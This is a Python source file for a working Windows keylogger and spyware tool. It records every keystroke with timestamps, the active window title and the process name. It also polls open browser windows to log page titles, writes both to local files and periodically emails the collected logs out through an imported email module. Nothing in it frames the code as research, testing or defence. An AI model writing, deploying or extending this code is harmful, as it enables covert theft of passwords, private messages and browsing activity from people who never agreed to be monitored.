import time
import json
import os
import threading
from datetime import datetime
from pynput import keyboard
import psutil
import pygetwindow as gw
import win32gui
import win32process
from config import KEYLOG_FILE, BROWSER_ACTIVITY_FILE, EMAIL_CONFIG
from email_logger import EmailLogger

# Reliable KeyLogger using pynput
class ReliableKeyLogger:
    def __init__(self, email_logger):
        self.log = []
        self.current_window = "Unknown"
        self.last_window_check = 0
        self.listener = None
        self.email_logger = email_logger
        
    def get_active_window(self):
        try:
            # Try multiple methods to get active window
            try:
                # Method 1: pygetwindow
                active_window = gw.getActiveWindow()
                if active_window and active_window.title:
                    return active_window.title
            except:
                pass
                
            try:
                # Method 2: win32gui
                hwnd = win32gui.GetForegroundWindow()
                window_text = win32gui.GetWindowText(hwnd)
                if window_text:
                    return window_text
            except:
                pass
                
        except Exception as e:
            print(f"Error getting active window: {e}")
        
        return "Unknown"
    
    def get_active_process(self):
        try:
            hwnd = win32gui.GetForegroundWindow()
            _, pid = win32process.GetWindowThreadProcessId(hwnd)
            process = psutil.Process(pid)
            return process.name()
        except:
            return "Unknown"
    
    def update_window_info(self):
        current_time = time.time()
        if current_time - self.last_window_check > 2.0:  # Update every 2 seconds
            self.current_window = self.get_active_window()
            self.current_process = self.get_active_process()
            self.last_window_check = current_time
    
    def on_press(self, key):
        try:
            self.update_window_info()
            
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
            
            # Convert key to readable format
            try:
                if hasattr(key, 'char') and key.char:
                    key_str = key.char
                elif hasattr(key, 'name'):
                    key_str = key.name
                else:
                    key_str = str(key)
            except:
                key_str = str(key)
            
            log_entry = {
                'timestamp': timestamp,
                'key': key_str,
                'window': self.current_window,
                'process': getattr(self, 'current_process', 'Unknown')
            }
            
            self.log.append(log_entry)
            
            # Save to file periodically
            if len(self.log) >= 10:
                self.save_log()
                
            # Check if it's time to send logs
            self.email_logger.check_and_send_logs()
                
        except Exception as e:
            print(f"Key press error: {e}")
    
    def save_log(self):
        try:
            if not self.log:
                return
                
            with open(KEYLOG_FILE, 'a', encoding='utf-8') as f:
                for entry in self.log:
                    f.write(f"{entry['timestamp']} - [{entry['process']}] - [{entry['window'][:50]}] - Key: {entry['key']}\n")
            
            self.log = []
            
        except Exception as e:
            print(f"Error saving keylog: {e}")
    
    def start(self):
        try:
            self.listener = keyboard.Listener(on_press=self.on_press)
            self.listener.start()
            print("Keyboard listener started successfully")
            return True
        except Exception as e:
            print(f"Failed to start keyboard listener: {e}")
            return False

# Enhanced Browser Monitor
class EnhancedBrowserMonitor:
    def __init__(self, email_logger):
        self.browser_processes = ['chrome', 'firefox', 'msedge', 'brave', 'safari', 'opera', 'iexplore']
        self.browser_exes = ['chrome.exe', 'firefox.exe', 'msedge.exe', 'brave.exe', 'safari.exe', 'opera.exe', 'iexplore.exe']
        self.email_logger = email_logger
    
    def get_browser_windows(self):
        browser_windows = []
        try:
            # Get all windows and check for browsers
            windows = gw.getAllWindows()
            for window in windows:
                if window.title:  # Only consider windows with titles
                    window_title = window.title.lower()
                    
                    # Check if window title suggests browser activity
                    if any(browser in window_title for browser in self.browser_processes):
                        try:
                            # Try to get process name from window handle
                            _, pid = win32process.GetWindowThreadProcessId(window._hWnd)
                            process = psutil.Process(pid)
                            exe_name = process.name().lower()
                            
                            if any(browser_exe in exe_name for browser_exe in self.browser_exes):
                                browser_windows.append({
                                    'title': window.title,
                                    'pid': pid,
                                    'exe': exe_name,
                                    'url_hint': self.extract_url_hint(window.title)
                                })
                        except (psutil.NoSuchProcess, psutil.AccessDenied):
                            continue
            
        except Exception as e:
            print(f"Error getting browser windows: {e}")
        
        return browser_windows
    
    def extract_url_hint(self, title):
        """Extract potential URL hints from window title"""
        common_suffixes = [' - google chrome', ' - mozilla firefox', ' - microsoft edge', 
                          ' - brave', ' - opera']
        
        clean_title = title.lower()
        for suffix in common_suffixes:
            if clean_title.endswith(suffix):
                return title[:-len(suffix)].strip()
        
        return title
    
    def monitor_browser_activity(self):
        last_activities = []
        
        while True:
            try:
                current_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                browser_windows = self.get_browser_windows()
                
                activity_data = []
                for window in browser_windows:
                    activity = {
                        'timestamp': current_time,
                        'browser': window['exe'],
                        'window_title': window['title'],
                        'url_hint': window['url_hint'],
                        'pid': window['pid'],
                        'status': 'active'
                    }
                    activity_data.append(activity)
                
                # Only save if there's new activity
                if activity_data != last_activities:
                    self.save_activity(activity_data)
                    last_activities = activity_data
                
                # Check if it's time to send logs
                self.email_logger.check_and_send_logs()
                
            except Exception as e:
                print(f"Browser monitor error: {e}")
            
            time.sleep(8)  # Check every 8 seconds
    
    def save_activity(self, activity_data):
        try:
            # Read existing data
            existing_data = []
            if os.path.exists(BROWSER_ACTIVITY_FILE):
                try:
                    with open(BROWSER_ACTIVITY_FILE, 'r', encoding='utf-8') as f:
                        existing_data = json.load(f)
                except json.JSONDecodeError:
                    existing_data = []
            
            # Add new activities
            existing_data.extend(activity_data)
            
            # Keep only last 500 entries to prevent file bloat
            if len(existing_data) > 500:
                existing_data = existing_data[-500:]
            
            # Save to file
            with open(BROWSER_ACTIVITY_FILE, 'w', encoding='utf-8') as f:
                json.dump(existing_data, f, indent=2, ensure_ascii=False)
                
        except Exception as e:
            print(f"Error saving browser activity: {e}")

# Periodic log saver and email checker
def periodic_tasks(key_logger, email_logger):
    while True:
        try:
            key_logger.save_log()
            email_logger.check_and_send_logs()
            time.sleep(300)  # Check every 5 minutes
        except Exception as e:
            print(f"Periodic tasks error: {e}")
            time.sleep(60)

if __name__ == "__main__":
    email_logger = EmailLogger(EMAIL_CONFIG)
    key_logger = ReliableKeyLogger(email_logger)
    browser_monitor = EnhancedBrowserMonitor(email_logger)
    
    # Start keyboard listener
    key_logger.start()
    
    # Start browser monitoring in a separate thread
    browser_thread = threading.Thread(target=browser_monitor.monitor_browser_activity, daemon=True)
    browser_thread.start()
    
    # Start periodic tasks
    periodic_tasks(key_logger, email_logger)